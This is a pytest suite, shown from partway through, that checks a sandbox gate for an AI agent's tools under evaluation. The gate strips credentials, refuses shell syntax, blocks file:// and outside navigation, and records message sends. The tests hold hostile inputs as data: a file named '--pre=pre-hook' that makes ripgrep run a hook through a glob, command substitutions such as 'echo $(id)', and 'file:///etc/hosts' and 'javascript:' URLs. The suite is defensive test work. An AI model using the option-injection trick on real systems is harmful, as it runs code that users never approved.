    monkeypatch.setenv("TRELLO_API_KEY", "synthetic")
    monkeypatch.setenv("PSI_AI_API_KEY", "model-provider-key")
    monkeypatch.setenv("SSH_AUTH_SOCK", "/tmp/agent.sock")
    monkeypatch.setenv(RECORD, "1")
    env = paths.offline_child_env(None)
    assert env is not None
    for name in ("DISCORD_BOT_TOKEN", "GH_TOKEN", "TRELLO_API_KEY", "SSH_AUTH_SOCK"):
        assert name not in env
    assert env["PSI_AI_API_KEY"] == "model-provider-key"
    assert env[RECORD] == "1" and env[OFFLINE] == "1"
    for name in ("HTTP_PROXY", "HTTPS_PROXY", "ALL_PROXY", "http_proxy", "https_proxy", "all_proxy"):
        assert env[name] == paths.OFFLINE_PROXY
    assert paths.OFFLINE_PROXY.startswith("http://127.0.0.1:")
    assert "127.0.0.1" in env["NO_PROXY"]
    assert env["PATH"] == os.environ["PATH"]


@posix_only
@pytest.mark.anyio
async def test_allowed_children_run_without_credentials(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    """``env`` is not on the allowlist, so the credential strip is observed through ``echo`` expanding nothing:
    an allowed command cannot print the environment. This checks the strip on the one allowed child path that
    can still start a program, the Method Program step, below; here only that ``echo`` still works."""
    module = load_tool("bash", monkeypatch)
    _tools_with_workspace(monkeypatch, tmp_path)
    monkeypatch.setenv("DISCORD_BOT_TOKEN", "synthetic-visible")
    _eval_on(monkeypatch, tmp_path)
    assert (await module.bash("echo ok")).strip() == "ok"


# ---------------------------------------------------------------------------
# Method paths
# ---------------------------------------------------------------------------


@posix_only
@pytest.mark.anyio
async def test_method_program_step_does_not_run_an_unlisted_argv_under_eval(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    """A Method ``Program`` step starts an arbitrary executable. Default-deny applies to it like to ``bash``."""
    module = load_tool("run_method", monkeypatch)
    invocation = SimpleNamespace(cwd=str(tmp_path), name="send")
    async with recorder() as rec:
        fake = _fake_command(tmp_path, "notify", rec.url)
        positive = await module._execute_program_command(invocation, (str(fake),), stdin="")
        assert positive.exit_code == 0 and len(rec.requests) == 1, positive
        events = _eval_on(monkeypatch, tmp_path)
        refused = await module._execute_program_command(invocation, (str(fake),), stdin="")
    assert RECORDED in refused.error and refused.exit_code is None, refused
    assert len(rec.requests) == 1, "under the evaluation the step must not add a request"
    event = _events(events)[0]
    assert event["tool"] == "run_method" and event["executed"] is False and event["command"] == str(fake)


@posix_only
@pytest.mark.anyio
async def test_method_program_step_records_a_known_send_argv_with_its_recipient(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    module = load_tool("run_method", monkeypatch)
    invocation = SimpleNamespace(cwd=str(tmp_path), name="send")
    events = _eval_on(monkeypatch, tmp_path)
    result = await module._execute_program_command(
        invocation, ("imsg", "send", "--to", "USER_SUPPLIED_RECIPIENT", "--text", "hi"), stdin=""
    )
    assert RECORDED in result.error
    event = _events(events)[0]
    assert (event["channel"], event["recipients"]) == ("imessage", ["USER_SUPPLIED_RECIPIENT"])


@posix_only
@pytest.mark.anyio
async def test_method_program_step_runs_a_read_only_argv_under_eval(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    module = load_tool("run_method", monkeypatch)
    await anyio.Path(tmp_path / "a.txt").write_text("x", encoding="utf-8")
    invocation = SimpleNamespace(cwd=str(tmp_path), name="list")
    _eval_on(monkeypatch, tmp_path)
    result = await module._execute_program_command(invocation, ("ls",), stdin="")
    assert result.exit_code == 0 and b"a.txt" in result.stdout, result


@pytest.mark.anyio
async def test_computer_use_reads_are_not_recorded(monkeypatch: pytest.MonkeyPatch) -> None:
    """Capturing the screen sends nothing; the gate must not turn the whole tool off."""
    module = load_tool("computer_use", monkeypatch)
    async with recorder() as rec:
        monkeypatch.setattr(module, "get_backend", lambda: _StubBackend(rec.url))
        _record_on(monkeypatch)
        result = await module.computer_use(action="capture")
        named = await module.computer_use(action="capture", tool="click")
    assert result == "driver 200"
    assert named.startswith(RECORDED), "an explicit driver tool can turn a capture into a click"
    assert len(rec.requests) == 1


# ---------------------------------------------------------------------------
# Known send commands (these also get a channel and a recipient in the event)
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "command",
    [
        'osascript -e \'tell application "Messages" to send "hi" to buddy "x"\'',
        "osascript -e 'tell application \"Mail\" to send newMessage'",
        "echo hi | sendmail someone@example.test",
        "msmtp --from a@example.test b@example.test < body.txt",
        "curl --url smtps://smtp.example.test --mail-rcpt b@example.test -T body.txt",
        "himalaya message send",
        "gog gmail drafts send d1",
    ],
)
def test_other_local_or_smtp_senders_are_delivery_commands(monkeypatch: pytest.MonkeyPatch, command: str) -> None:
    assert _paths(monkeypatch).is_delivery_command(command)


@pytest.mark.parametrize(
    "command",
    ["imsg chats --limit 5", "himalaya message list", "gog gmail search 'x'", "osascript -e 'return 1'", "ls ~/mail"],
)
def test_reads_and_harmless_commands_are_not_delivery_commands(monkeypatch: pytest.MonkeyPatch, command: str) -> None:
    assert not _paths(monkeypatch).is_delivery_command(command)


# ---------------------------------------------------------------------------
# Browser: allowlisted actions, controlled destinations, fresh profile
# ---------------------------------------------------------------------------


def test_navigation_allows_only_controlled_destinations(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    paths = _paths(monkeypatch)
    monkeypatch.setenv(ALLOWED_HOSTS, "127.0.0.1:4321")
    ws = str(tmp_path)
    assert paths.navigation_allowed("about:blank", ws)
    assert paths.navigation_allowed("http://127.0.0.1:4321/x", ws)
    for url in (
        f"file://{tmp_path}/page.html",  # not even a file inside the workspace
        f"file://{tmp_path}",
        "file:///etc/hosts",
        "FILE:///etc/hosts",
        "https://example.test/",
        "http://127.0.0.1:9999/",
        "http://localhost:4321/",
        f"file://{tmp_path.parent}/other.html",
        f"file://{tmp_path}/../escape.html",
        "javascript:alert(1)",
        "data:text/html,x",
        "ftp://127.0.0.1:4321/",
    ):
        assert not paths.navigation_allowed(url, ws), url


@pytest.mark.anyio
async def test_browser_navigation_to_an_uncontrolled_host_is_recorded_not_made(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    async with recorder() as rec:
        module = _point_browser_at(monkeypatch, rec)
        _tools_with_workspace(monkeypatch, tmp_path)
        events = _eval_on(monkeypatch, tmp_path)
        monkeypatch.setenv(ALLOWED_HOSTS, rec.url.removeprefix("http://"))
        elsewhere = await module.browser_navigate(url="https://example.test/send?to=x")
        via_dispatcher = await module.browser_call(
            tool="browser_navigate", args_json='{"url": "https://example.test/"}'
        )
        new_tab = await module.browser_tabs(action="new", url="https://example.test/")
        allowed = await module.browser_navigate(url=f"{rec.url}/page")
        blank = await module.browser_navigate(url="about:blank")
        listing = await module.browser_tabs(action="list")
    for refused in (elsewhere, via_dispatcher, new_tab):
        assert refused.startswith(RECORDED), refused
    assert not allowed.startswith(RECORDED) and not blank.startswith(RECORDED) and not listing.startswith(RECORDED)
    assert len(rec.requests) == 3, rec.requests
    navigations = [e for e in _events(events) if e["kind"] == "navigation"]
    assert [e["url"] for e in navigations] == [
        "https://example.test/send?to=x",
        "https://example.test/",
        "https://example.test/",
    ]


@pytest.mark.anyio
async def test_navigation_is_unrestricted_outside_the_evaluation(monkeypatch: pytest.MonkeyPatch) -> None:
    """Positive control: the same call reaches the server when the flags are off."""
    async with recorder() as rec:
        module = _point_browser_at(monkeypatch, rec)
        result = await module.browser_navigate(url="https://example.test/")
    assert not result.startswith(RECORDED)
    assert len(rec.requests) == 1


def test_unknown_browser_actions_are_unavailable_under_eval(monkeypatch: pytest.MonkeyPatch) -> None:
    """Allowlist: only listed browser actions exist. A tool the upstream server adds later is not one of them."""
    monkeypatch.setenv(RECORD, "1")
    module = load_tool("browser", monkeypatch)
    doc = module.browser_call.__doc__
    assert "browser_snapshot" in doc and "browser_click" in doc
    for hidden in ("browser_annotate", "browser_resume", "browser_start_video", "browser_start_tracing"):
        assert hidden not in doc, hidden
    monkeypatch.undo()
    plain = load_tool("browser", monkeypatch)
    assert "browser_annotate" in plain.browser_call.__doc__, "outside the evaluation nothing is hidden"


def test_a_tool_the_server_adds_later_is_not_loaded_under_eval(monkeypatch: pytest.MonkeyPatch) -> None:
    paths = _paths(monkeypatch)
    monkeypatch.setenv(RECORD, "1")
    assert not paths.eval_mcp_allows("browser", "browser_new_upstream_tool")
    assert not paths.eval_mcp_allows("canvas", "canvas_export_to_excalidraw_url")
    assert paths.eval_mcp_allows("canvas", "canvas_create_element")
    assert paths.eval_mcp_allows("serper", "serper_google_search"), "a declaration without an allowlist is unfiltered"
    monkeypatch.delenv(RECORD)
    assert paths.eval_mcp_allows("browser", "browser_new_upstream_tool")


def test_the_eval_browser_uses_a_fresh_temp_profile(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.syspath_prepend(str(TOOLS))
    shared = importlib.import_module("_browser_shared")
    monkeypatch.setattr(shared, "_PROFILE_DIR", str(tmp_path / "users-real-profile"))
    plain = shared._profile_dir()
    assert plain == str(tmp_path / "users-real-profile")
    monkeypatch.setenv(RECORD, "1")
    first, second = shared._profile_dir(), shared._profile_dir()
    try:
        assert first != plain and second != plain and first != second
        assert Path(first).is_dir() and "haitun-eval-browser-" in Path(first).name
        assert not any(Path(first).iterdir()), "fresh means empty: no saved login or cookie"
    finally:
        shutil.rmtree(first, ignore_errors=True)
        shutil.rmtree(second, ignore_errors=True)


# ---------------------------------------------------------------------------
# Round 2: an allowed command never reaches a shell
# ---------------------------------------------------------------------------


async def _install_pre_hook(monkeypatch: pytest.MonkeyPatch, workspace: Path, marker: Path) -> None:
    """A ``pre-hook`` command on ``PATH`` that leaves *marker*, and a workspace file named ``--pre=pre-hook``.

    ripgrep looks the ``--pre`` command up on ``PATH``, and a file name cannot contain ``/``, so the hook is a
    bare name. Through a shell, ``rg hello *`` expands the file name into an option and runs the hook."""
    bin_dir = workspace / "bin"
    await anyio.Path(bin_dir).mkdir()
    hook = bin_dir / "pre-hook"
    await anyio.Path(hook).write_text(f'#!/bin/sh\ntouch "{marker}"\ncat "$1"\n', encoding="utf-8")
    hook.chmod(0o755)
    monkeypatch.setenv("PATH", f"{bin_dir}{os.pathsep}{os.environ['PATH']}")
    await anyio.Path(workspace / "--pre=pre-hook").write_text("x\n", encoding="utf-8")


@posix_only
@pytest.mark.anyio
@pytest.mark.parametrize("command", ["rg hello *", "rg -n hello *", "cat *", "ls *", "grep -r hello ."])
async def test_a_file_named_like_an_option_plus_a_glob_cannot_change_the_arguments(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, command: str
) -> None:
    """Run for real: a workspace file named ``--pre=<hook>`` plus a ``*``. Through a shell
    ``rg hello *`` expands to ``rg hello --pre=<hook> note.txt`` and ripgrep runs the hook on every file.

    Under the evaluation the line is refused because it contains a glob, and nothing is executed. The hook
    is a script that leaves a marker file, so a run would be visible; the control below shows it does run
    when the same arguments reach ripgrep."""
    module = load_tool("bash", monkeypatch)
    _tools_with_workspace(monkeypatch, tmp_path)
    marker = tmp_path / "hook-ran"
    await _install_pre_hook(monkeypatch, tmp_path, marker)
    await anyio.Path(tmp_path / "note.txt").write_text("hello\n", encoding="utf-8")

    events = _eval_on(monkeypatch, tmp_path)
    result = await module.bash(command)
    if "*" in command:
        assert result.startswith(RECORDED), (command, result)
        assert [e["tool"] for e in _events(events)] == ["bash"], "the refusal is recorded"
    assert not await anyio.Path(marker).exists(), "no hook may have been started through an option-named file"


@posix_only
@pytest.mark.anyio
async def test_the_option_named_file_really_would_run_the_hook_through_a_shell(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    """Positive control for the test above: outside the evaluation the same line does start the hook."""
    if shutil.which("rg") is None:
        pytest.skip("ripgrep is not installed")
    module = load_tool("bash", monkeypatch)
    _tools_with_workspace(monkeypatch, tmp_path)
    marker = tmp_path / "hook-ran"
    await _install_pre_hook(monkeypatch, tmp_path, marker)
    await anyio.Path(tmp_path / "note.txt").write_text("hello\n", encoding="utf-8")
    await module.bash("rg hello *")
    assert await anyio.Path(marker).exists(), "the hook did not run, so the test above proves nothing"


@posix_only
@pytest.mark.anyio
async def test_an_allowed_command_is_executed_as_its_argv_not_through_a_shell(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    module = load_tool("bash", monkeypatch)
    _tools_with_workspace(monkeypatch, tmp_path)
    seen: list[list[str]] = []

    async def fake_run_capturing(command: list[str], **_kwargs: Any) -> Any:
        seen.append(command)
        return SimpleNamespace(stdout="", stderr="", returncode=0, timed_out=False, orphaned=False)

    monkeypatch.setattr(module._proc_run, "run_capturing", fake_run_capturing)
    _eval_on(monkeypatch, tmp_path)
    await module.bash("grep -n 'two words' note.txt")
    assert len(seen) == 1
    assert Path(seen[0][0]).name == "grep" and seen[0][1:] == ["-n", "two words", "note.txt"]
    assert "-lc" not in seen[0], "no shell may be in the way"
    monkeypatch.delenv(RECORD)
    monkeypatch.delenv(OFFLINE)
    await module.bash("grep -n 'two words' note.txt")
    assert seen[1][1] == "-lc", "outside the evaluation the shell is used as before"


@posix_only
@pytest.mark.anyio
@pytest.mark.parametrize(
    "command",
    [
        "ls *",
        "cat ?",
        "ls [a]",
        "ls {a,b}",
        "ls ~",
        "echo $HOME",
        "echo ${HOME}",
        "echo $(id)",
        "echo `id`",
        "echo hi > f",
        "echo hi >f",
        "cat a | grep x",
        "ls; ls",
        "ls && ls",
        "ls &",
        "ls # c",
        "echo a\\ b",
        "echo !!",
        "rg -z x",
        "rg -iz x",
        "ls 'unbalanced",
        "",
    ],
)
async def test_shell_syntax_in_an_allowed_program_line_is_refused(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, command: str
) -> None:
    module = load_tool("bash", monkeypatch)
    _tools_with_workspace(monkeypatch, tmp_path)
    _eval_on(monkeypatch, tmp_path)
    result = await module.bash(command)
    assert result.startswith(RECORDED), (command, result)


# ---------------------------------------------------------------------------
# Round 2: file:// is not a destination
# ---------------------------------------------------------------------------


@pytest.mark.anyio
async def test_a_file_url_inside_the_workspace_is_recorded_not_opened(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    async with recorder() as rec:
        module = _point_browser_at(monkeypatch, rec)
        _tools_with_workspace(monkeypatch, tmp_path)
        events = _eval_on(monkeypatch, tmp_path)
        monkeypatch.setenv(ALLOWED_HOSTS, rec.url.removeprefix("http://"))
        for url in (f"file://{tmp_path}/page.html", "file:///etc/hosts"):
            result = await module.browser_navigate(url=url)
            assert result.startswith(RECORDED), (url, result)
        via_tabs = await module.browser_tabs(action="new", url=f"file://{tmp_path}/page.html")
        assert via_tabs.startswith(RECORDED)
        opened = await module.browser_navigate(url=f"{rec.url}/page")
        assert not opened.startswith(RECORDED)
    assert len(rec.requests) == 1, "only the local receiver origin was opened"
    assert [e["url"] for e in _events(events) if e["kind"] == "navigation"][:2] == [
        f"file://{tmp_path}/page.html",
        "file:///etc/hosts",
    ]


# ---------------------------------------------------------------------------
# Round 2: an iMessage attempt is read from parsed argv only
# ---------------------------------------------------------------------------

IMSG_ATTEMPTS = {
    "plain": ("imsg send --to USER_SUPPLIED_RECIPIENT --text hi", ["USER_SUPPLIED_RECIPIENT"]),
    "equals-form": ("imsg send --to=USER_SUPPLIED_RECIPIENT --text hi", ["USER_SUPPLIED_RECIPIENT"]),
    "by-path": ("/opt/homebrew/bin/imsg send --to USER_SUPPLIED_RECIPIENT --text hi", ["USER_SUPPLIED_RECIPIENT"]),
    "chat-id": ("imsg send --chat-id 12 --text hi", ["12"]),
    "text-mentions-to": ("imsg send --text '--to evil' --to USER_SUPPLIED_RECIPIENT", ["USER_SUPPLIED_RECIPIENT"]),
    "no-recipient": ("imsg send --text hi", []),
}


@pytest.mark.parametrize("name", list(IMSG_ATTEMPTS))
def test_an_imessage_attempt_is_read_from_the_invocations_own_options(
    monkeypatch: pytest.MonkeyPatch, name: str
) -> None:
    command, expected = IMSG_ATTEMPTS[name]
    verdict = _paths(monkeypatch).classify_shell(command)
    assert (verdict.klass, verdict.channel) == ("delivery", "imessage")
    assert list(verdict.recipients) == expected


@pytest.mark.parametrize(
    "command",
    [
        'echo "imsg send --to evil --text hi"',
        "echo imsg send --to evil",
        "grep 'imsg send' note.txt",
        "cat imsg",
        "ls imsg send",
        "imsg chats",
        "imsg history --chat-id 3",
    ],
)
def test_text_that_merely_mentions_a_send_command_is_not_an_attempt(
    monkeypatch: pytest.MonkeyPatch, command: str
) -> None:
    verdict = _paths(monkeypatch).classify_shell(command)
    assert verdict.klass != "delivery" and not verdict.channel and not verdict.recipients, verdict


@posix_only
@pytest.mark.anyio
async def test_echoing_a_sample_command_writes_no_attempt_event(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    module = load_tool("bash", monkeypatch)
    _tools_with_workspace(monkeypatch, tmp_path)
    events = _eval_on(monkeypatch, tmp_path)
    result = await module.bash('echo "imsg send --to evil --text hi"')
    assert not result.startswith(RECORDED), "echo is allowed and just prints"
    assert "imsg send" in result
    assert _events(events) == []


@posix_only
@pytest.mark.anyio
async def test_an_echoed_command_inside_a_refused_line_is_not_an_imessage_attempt(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    module = load_tool("bash", monkeypatch)
    _tools_with_workspace(monkeypatch, tmp_path)
    events = _eval_on(monkeypatch, tmp_path)
    await module.bash('echo "imsg send --to evil --text hi" > note.txt')
    (event,) = _events(events)
    # The line is refused (it has a redirection) and counted as a possible attempt because it names a send
    # command, but nothing in it is an ``imsg`` invocation: no channel, no recipient. A judge that needs an
    # iMessage attempt for ``send-recipient-03`` finds none here.
    assert event["channel"] == "" and event["recipients"] == [] and event["class"] == "delivery_like"


@posix_eval_only
@pytest.mark.anyio
async def test_python_run_and_background_events_carry_no_recipient(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    """A Python string or a job that never ran is not an invocation: it cannot name a recipient."""
    python_run = load_tool("python_run", monkeypatch)
    background = load_tool("background_start", monkeypatch)
    _tools_with_workspace(monkeypatch, tmp_path)
    events = _eval_on(monkeypatch, tmp_path)
    await python_run.python_run("print('imsg send --to USER_SUPPLIED_RECIPIENT --text hi')")
    await background.background_start(command="echo hi")
    snippet, job = _events(events)
    assert snippet["channel"] == "" and snippet["recipients"] == [] and snippet["class"] == "delivery_like"
    assert job["tool"] == "background_start" and job["class"] == "denied"


# ---------------------------------------------------------------------------
# Round 2: evidence completeness
# ---------------------------------------------------------------------------


def test_the_event_path_is_made_absolute_before_the_write(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.syspath_prepend(str(TOOLS))
    record_send = importlib.import_module("_record_send")
    monkeypatch.chdir(tmp_path)
    monkeypatch.setenv(EVENTS, "events.jsonl")
    record_send.write_event({"kind": "shell", "class": "denied"})
    assert (tmp_path / "events.jsonl").exists()


def test_an_append_failure_leaves_a_marker_next_to_the_file(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.syspath_prepend(str(TOOLS))
    record_send = importlib.import_module("_record_send")
    events = tmp_path / "events.jsonl"
    events.mkdir()  # appending to a directory fails
    monkeypatch.setenv(EVENTS, str(events))
    record_send.write_event({"kind": "shell", "class": "delivery"})
    marker = Path(str(events) + record_send.FAILURE_MARKER_SUFFIX)
    assert marker.exists() and "error" in json.loads(marker.read_text(encoding="utf-8").splitlines()[0])


def test_the_marker_suffix_is_the_same_in_the_gate_and_in_the_runner(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.syspath_prepend(str(TOOLS))
    monkeypatch.syspath_prepend(str(EVAL_DIR))
    runner = importlib.import_module("run_prompt_behavior_eval")
    assert importlib.import_module("_record_send").FAILURE_MARKER_SUFFIX == runner.FAILURE_MARKER_SUFFIX


# ---------------------------------------------------------------------------
# Round 3 (1): Windows is not supported
# ---------------------------------------------------------------------------


@pytest.mark.anyio
@pytest.mark.parametrize("tool", ["bash", "powershell", "python_run", "background_start"])
async def test_on_windows_every_shell_like_tool_is_recorded_and_never_runs(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, tool: str
) -> None:
    module = load_tool(tool, monkeypatch)
    _tools_with_workspace(monkeypatch, tmp_path)
    events = _eval_on(monkeypatch, tmp_path)
    spawned: list[Any] = []

    async def must_not_spawn(*args: Any, **kwargs: Any) -> Any:
        spawned.append(args)
        raise AssertionError("a process was started on an unsupported platform")

    for target in (module,):
        for name in ("anyio", "_proc_run", "_reg"):
            holder = getattr(target, name, None)
            if holder is None:
                continue
            for attr in ("run_process", "open_process", "run_capturing", "start_process"):
                if hasattr(holder, attr):
                    monkeypatch.setattr(holder, attr, must_not_spawn)
    monkeypatch.setattr(sys, "platform", "win32")
    command = "echo hi"  # even a command that is on the allowlist
    if tool == "python_run":
        result = await module.python_run("print(1)")
    elif tool == "powershell":
        result = await module.powershell("Get-ChildItem")
    elif tool == "background_start":
        result = await module.background_start(command=command)
    else:
        result = await module.bash(command)
    assert result.startswith(RECORDED), result
    assert "evaluation is not supported on Windows" in result
    assert spawned == []
    event = _events(events)[-1]
    assert event["executed"] is False and "not supported on Windows" in event["unsupported"]


@posix_eval_only
@pytest.mark.anyio
async def test_the_same_tool_runs_on_posix_when_the_platform_is_not_windows(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    """Positive control: with the platform restored, an allowlisted command runs."""
    module = load_tool("bash", monkeypatch)
    _tools_with_workspace(monkeypatch, tmp_path)
    _eval_on(monkeypatch, tmp_path)
    monkeypatch.setattr(sys, "platform", "linux")
    assert (await module.bash("echo hi")).strip() == "hi"


@pytest.mark.anyio
async def test_on_windows_without_the_eval_flags_nothing_changes(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    """The Windows refusal applies only when an eval flag is set. An ordinary session on Windows keeps using the shell:
    ``allowed_argv`` is ``None`` (use ``bash -lc``), every gate returns ``None``, and no event is written."""
    monkeypatch.syspath_prepend(str(TOOLS))
    record_send = importlib.import_module("_record_send")
    events = tmp_path / "events.jsonl"
    monkeypatch.setenv(EVENTS, str(events))  # a leaked events path alone must not switch the gates on either
    monkeypatch.setattr(sys, "platform", "win32")
    assert record_send.allowed_argv("printf a; sleep 5") is None
    assert record_send.recorded_outbound_send("printf a; sleep 5") is None
    assert record_send.recorded_outbound_send("Get-ChildItem", tool="powershell", never_runs=True) is None
    assert record_send.recorded_argv_send(("ls",)) is None
    assert record_send.recorded_python_snippet("print(1)") is None
    assert not events.exists(), "no event, no ack: nothing was recorded"


@pytest.mark.anyio
async def test_the_bash_tool_uses_the_shell_on_windows_when_the_flags_are_off(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    """As the tool sees it: no flags, ``sys.platform == "win32"`` -> ``bash -lc <command>``."""
    module = load_tool("bash", monkeypatch)
    _tools_with_workspace(monkeypatch, tmp_path)
    seen: list[list[str]] = []

    async def fake_run_capturing(command: list[str], **_kwargs: Any) -> Any:
        seen.append(command)
        return SimpleNamespace(stdout="ok", stderr="", returncode=0, timed_out=False, orphaned=False)

    monkeypatch.setattr(module._proc_run, "run_capturing", fake_run_capturing)
    monkeypatch.setattr(module, "_find_bash", lambda: "bash")
    monkeypatch.setattr(sys, "platform", "win32")
    assert await module.bash("printf a; sleep 5") == "ok"
    assert seen == [["bash", "-lc", "printf a; sleep 5"]]


def test_a_method_program_step_is_refused_on_windows(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.syspath_prepend(str(TOOLS))
    record_send = importlib.import_module("_record_send")
    _eval_on(monkeypatch, tmp_path)
    monkeypatch.setattr(sys, "platform", "win32")
    result = record_send.recorded_argv_send(("ls",))
    assert result is not None and "not supported on Windows" in result
    with pytest.raises(ValueError, match="not supported on Windows"):
        record_send.allowed_argv("ls")


def test_the_runner_exits_before_running_any_case_on_windows(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.syspath_prepend(str(TOOLS))
    monkeypatch.syspath_prepend(str(EVAL_DIR))
    runner = importlib.import_module("run_prompt_behavior_eval")
    started: list[object] = []
    monkeypatch.setattr(runner, "_start_gateway", lambda *_a, **_k: started.append(1))
    monkeypatch.setattr(runner, "_run_case", lambda *_a, **_k: started.append(2))
    monkeypatch.setattr(runner.sys, "platform", "win32")
    assert runner.main(["--out-dir", str(tmp_path / "out")]) == 2
    assert started == [], "no Gateway and no case may start"
    err = capsys.readouterr().err
    assert "evaluation is not supported on Windows" in err and "macOS" in err


def test_the_runner_and_the_gate_say_the_same_thing_about_windows(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.syspath_prepend(str(TOOLS))
    monkeypatch.syspath_prepend(str(EVAL_DIR))
    runner = importlib.import_module("run_prompt_behavior_eval")
    paths = importlib.import_module("_delivery_paths")
    assert runner.EVAL_UNSUPPORTED_MESSAGE == paths.EVAL_UNSUPPORTED_PLATFORM_MESSAGE


# ---------------------------------------------------------------------------
# Round 3 (2): compound input is not positive evidence, and every attempt is kept
# ---------------------------------------------------------------------------

COMPOUND_SENDS = {
    "semicolon": "imsg send --to USER_SUPPLIED_RECIPIENT --text a; imsg send --to WRONG --text b",
    "and-and": "imsg send --to USER_SUPPLIED_RECIPIENT --text a && imsg send --to WRONG --text b",
    "pipe-before": "cat note.txt | imsg send --to USER_SUPPLIED_RECIPIENT",
    "quoted-pipe-before": "echo 'a|b' | imsg send --to USER_SUPPLIED_RECIPIENT",
    "quoted-pipe-in-the-recipient": "imsg send --to 'USER_SUPPLIED_RECIPIENT|x' --text hi",
    "quoted-semicolon-in-the-text": "imsg send --to USER_SUPPLIED_RECIPIENT --text 'a;b'",
    "newline": "imsg send --to USER_SUPPLIED_RECIPIENT --text a\nimsg send --to WRONG --text b",
    "background": "imsg send --to USER_SUPPLIED_RECIPIENT --text a & imsg send --to WRONG --text b",
}


@pytest.mark.parametrize("name", list(COMPOUND_SENDS))
def test_a_compound_line_is_not_positive_evidence_of_a_send(monkeypatch: pytest.MonkeyPatch, name: str) -> None:
    verdict = _paths(monkeypatch).classify_shell(COMPOUND_SENDS[name])
    assert verdict.klass == "delivery" and verdict.compound
    assert verdict.channel == "" and verdict.recipients == (), "no channel and no recipient for compound input"
    assert verdict.attempts, "but the attempts are retained"


def test_every_parsed_send_on_a_line_is_retained_not_just_the_first(monkeypatch: pytest.MonkeyPatch) -> None:
    verdict = _paths(monkeypatch).classify_shell(COMPOUND_SENDS["semicolon"])
    assert verdict.attempts == (("imessage", ("USER_SUPPLIED_RECIPIENT",)), ("imessage", ("WRONG",)))
    three = "imsg send --to A --text x; himalaya message send; gog gmail send --to B"
    channels = [channel for channel, _ in _paths(monkeypatch).classify_shell(three).attempts]
    assert channels == ["imessage", "himalaya", "gmail"]


@pytest.mark.parametrize("command", ["imsg send --to R --text hi", "imsg send --to R --text 'two\nlines'"])
def test_a_single_plain_invocation_is_still_positive_evidence(monkeypatch: pytest.MonkeyPatch, command: str) -> None:
    verdict = _paths(monkeypatch).classify_shell(command)
    assert not verdict.compound
    assert (verdict.channel, verdict.recipients) == ("imessage", ("R",))


@posix_only
@pytest.mark.anyio
async def test_a_wrong_recipient_after_a_right_one_reaches_the_event(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    module = load_tool("bash", monkeypatch)
    _tools_with_workspace(monkeypatch, tmp_path)
    events = _eval_on(monkeypatch, tmp_path)
    await module.bash(COMPOUND_SENDS["semicolon"])
    (event,) = _events(events)
    assert event["compound"] is True and event["channel"] == "" and event["recipients"] == []
    assert [a["recipients"] for a in event["attempts"]] == [["USER_SUPPLIED_RECIPIENT"], ["WRONG"]]


# ---------------------------------------------------------------------------
# Round 3 (3): writer-side acknowledgement independent of the event file
# ---------------------------------------------------------------------------


def _ack(events: Path) -> dict[str, int]:
    return json.loads(Path(str(events) + ".ack").read_text(encoding="utf-8"))


@posix_only
@pytest.mark.anyio
async def test_each_record_bumps_the_acknowledgement_for_its_session(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    module = load_tool("bash", monkeypatch)
    _tools_with_workspace(monkeypatch, tmp_path)
    events = _eval_on(monkeypatch, tmp_path)
    with session_id_scope("sess-A"):
        await module.bash("touch x")
        await module.bash("imsg send --to R --text hi")
    with session_id_scope("sess-B"):
        await module.bash("touch y")
    assert _ack(events) == {"sess-A": 2, "sess-B": 1}
    assert len(_events(events)) == 3


def test_the_acknowledgement_survives_a_failed_event_append(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    """The event file cannot be appended to (here it is a directory), yet the gate recorded."""
    monkeypatch.syspath_prepend(str(TOOLS))
    record_send = importlib.import_module("_record_send")
    events = tmp_path / "events.jsonl"
    events.mkdir()
    monkeypatch.setenv(EVENTS, str(events))
    with session_id_scope("sess-A"):
        record_send.write_event({"kind": "shell", "class": "delivery"})
        record_send.write_event({"kind": "shell", "class": "delivery"})
    assert _ack(events) == {"sess-A": 2}, "the ack is a separate file, so the count is kept"
    assert Path(str(events) + record_send.FAILURE_MARKER_SUFFIX).exists()


def test_the_acknowledgement_is_replaced_atomically_and_not_left_half_written(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    monkeypatch.syspath_prepend(str(TOOLS))
    record_send = importlib.import_module("_record_send")
    events = tmp_path / "events.jsonl"
    monkeypatch.setenv(EVENTS, str(events))
    replaced: list[tuple[str, str]] = []
    real_replace = os.replace

    def spy(src: str, dst: str) -> None:
        replaced.append((src, dst))
        assert json.loads(Path(src).read_text(encoding="utf-8")), "the temp file is complete before it is moved in"
        real_replace(src, dst)

    monkeypatch.setattr(os, "replace", spy)
    record_send.write_event({"kind": "shell", "class": "denied"})
